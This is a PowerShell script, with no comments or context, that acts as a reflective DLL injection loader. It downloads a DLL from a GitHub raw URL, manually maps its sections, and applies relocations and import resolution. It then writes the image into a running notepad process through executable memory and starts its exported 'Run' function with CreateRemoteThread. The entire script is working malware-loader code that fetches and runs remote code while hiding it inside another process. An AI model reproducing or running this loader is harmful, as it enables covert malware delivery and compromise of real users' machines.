$src = @'
using System;
using System.Runtime.InteropServices;
public class W {
    [DllImport("kernel32")] public static extern IntPtr OpenProcess(uint a,bool b,uint c);
    [DllImport("kernel32")] public static extern IntPtr VirtualAllocEx(IntPtr h,IntPtr a,uint s,uint t,uint p);
    [DllImport("kernel32")] public static extern bool WriteProcessMemory(IntPtr h,IntPtr a,byte[]b,uint s,out uint w);
    [DllImport("kernel32")] public static extern IntPtr CreateRemoteThread(IntPtr h,IntPtr a,uint s,IntPtr f,IntPtr p,uint c,IntPtr i);
    [DllImport("kernel32")] public static extern IntPtr GetModuleHandleA(string n);
    [DllImport("kernel32")] public static extern IntPtr GetProcAddress(IntPtr h,string n);
}
'@
Add-Type -TypeDefinition $src

$dllBytes = (New-Object System.Net.WebClient).DownloadData("https://github.com/opendoor39/t/raw/refs/heads/main/internal.dll")

[int]$pe       = [BitConverter]::ToInt32($dllBytes, 0x3C)
[int]$numSec   = [BitConverter]::ToUInt16($dllBytes, $pe + 6)
[int]$optSize  = [BitConverter]::ToUInt16($dllBytes, $pe + 20)
[int]$secBase  = $pe + 24 + $optSize
[uint32]$imgSz = [BitConverter]::ToUInt32($dllBytes, $pe + 24 + 56)
[int]$hdrSz    = [int][BitConverter]::ToUInt32($dllBytes, $pe + 24 + 60)
[int64]$prefBase = [BitConverter]::ToInt64($dllBytes, $pe + 24 + 24)

$mapped = New-Object byte[] $imgSz
[Array]::Copy($dllBytes, 0, $mapped, 0, $hdrSz)
for ($i = 0; $i -lt $numSec; $i++) {
    [int]$o        = $secBase + $i * 40
    [uint32]$va    = [BitConverter]::ToUInt32($dllBytes, $o + 12)
    [uint32]$rawSz = [BitConverter]::ToUInt32($dllBytes, $o + 16)
    [uint32]$raw   = [BitConverter]::ToUInt32($dllBytes, $o + 20)
    if ($raw -gt 0 -and $rawSz -gt 0) {
        [Array]::Copy($dllBytes, [int]$raw, $mapped, [int]$va, [int]$rawSz)
    }
}

$npid = (Get-Process notepad -ErrorAction SilentlyContinue | Select-Object -First 1).Id
if (-not $npid) { return }

$hProc   = [W]::OpenProcess(0x1FFFFF, $false, [uint32]$npid)
$mem     = [W]::VirtualAllocEx($hProc, [IntPtr]::Zero, $imgSz, 0x3000, 0x40)
[int64]$newBase = $mem.ToInt64()
[int64]$delta   = $newBase - $prefBase

[int]$ddBase      = $pe + 24 + $optSize - 128
[uint32]$relocRva = [BitConverter]::ToUInt32($mapped, $ddBase + 5*8)
[uint32]$relocSz  = [BitConverter]::ToUInt32($mapped, $ddBase + 5*8 + 4)
[int]$rOff = [int]$relocRva; [int]$rEnd = $rOff + [int]$relocSz
while ($rOff -lt $rEnd) {
    [uint32]$pageRva = [BitConverter]::ToUInt32($mapped, $rOff)
    [uint32]$blkSz   = [BitConverter]::ToUInt32($mapped, $rOff + 4)
    if ($blkSz -eq 0) { break }
    [int]$ec = ([int]$blkSz - 8) / 2
    for ($j = 0; $j -lt $ec; $j++) {
        [uint16]$entry = [BitConverter]::ToUInt16($mapped, $rOff + 8 + $j*2)
        [int]$type = $entry -shr 12
        [int]$off  = $entry -band 0xFFF
        if ($type -eq 10) {
            [int]$t     = [int]$pageRva + $off
            [int64]$val = [BitConverter]::ToInt64($mapped, $t) + $delta
            [Array]::Copy([BitConverter]::GetBytes($val), 0, $mapped, $t, 8)
        }
    }
    $rOff += [int]$blkSz
}

[uint32]$importRva = [BitConverter]::ToUInt32($mapped, $ddBase + 1*8)
[int]$iOff = [int]$importRva
while ($true) {
    [uint32]$nameRva = [BitConverter]::ToUInt32($mapped, $iOff + 12)
    if ($nameRva -eq 0) { break }
    $dllName = ""; $k = [int]$nameRva
    while ($mapped[$k] -ne 0) { $dllName += [char]$mapped[$k]; $k++ }
    $hMod = [W]::GetModuleHandleA($dllName)
    if ($hMod -eq [IntPtr]::Zero) { $hMod = [W]::GetModuleHandleA($dllName.ToLower()) }

    [uint32]$iltRva = [BitConverter]::ToUInt32($mapped, $iOff)
    [uint32]$iatRva = [BitConverter]::ToUInt32($mapped, $iOff + 16)
    [int]$ilt = [int]$iltRva; [int]$iat = [int]$iatRva
    while ($true) {
        [int64]$entry = [BitConverter]::ToInt64($mapped, $ilt)
        if ($entry -eq 0) { break }
        $fnName = ""; $k = [int]($entry -band 0x7FFFFFFF) + 2
        while ($mapped[$k] -ne 0) { $fnName += [char]$mapped[$k]; $k++ }
        $fnPtr = [W]::GetProcAddress($hMod, $fnName)
        [Array]::Copy([BitConverter]::GetBytes($fnPtr.ToInt64()), 0, $mapped, $iat, 8)
        $ilt += 8; $iat += 8
    }
    $iOff += 20
}

[uint32]$eatRva  = [BitConverter]::ToUInt32($mapped, $ddBase)
[int]$numName    = [BitConverter]::ToInt32($mapped, $eatRva + 0x18)
[uint32]$addrRva = [BitConverter]::ToUInt32($mapped, $eatRva + 0x1C)
[uint32]$nameRva2= [BitConverter]::ToUInt32($mapped, $eatRva + 0x20)
[uint32]$ordRva  = [BitConverter]::ToUInt32($mapped, $eatRva + 0x24)
[int]$runRva = -1
for ($i = 0; $i -lt $numName; $i++) {
    [uint32]$nPtr = [BitConverter]::ToUInt32($mapped, $nameRva2 + $i*4)
    $name = ""; $k = [int]$nPtr
    while ($mapped[$k] -ne 0) { $name += [char]$mapped[$k]; $k++ }
    if ($name -eq "Run") {
        [uint16]$ord = [BitConverter]::ToUInt16($mapped, $ordRva + $i*2)
        $runRva = [BitConverter]::ToInt32($mapped, $addrRva + $ord*4)
        break
    }
}

$w = [uint32]0
[W]::WriteProcessMemory($hProc, $mem, $mapped, [uint32]$mapped.Length, [ref]$w) | Out-Null
$ep = [IntPtr]($newBase + $runRva)
[W]::CreateRemoteThread($hProc, [IntPtr]::Zero, 0, $ep, [IntPtr]::Zero, 0, [IntPtr]::Zero) | Out-Null
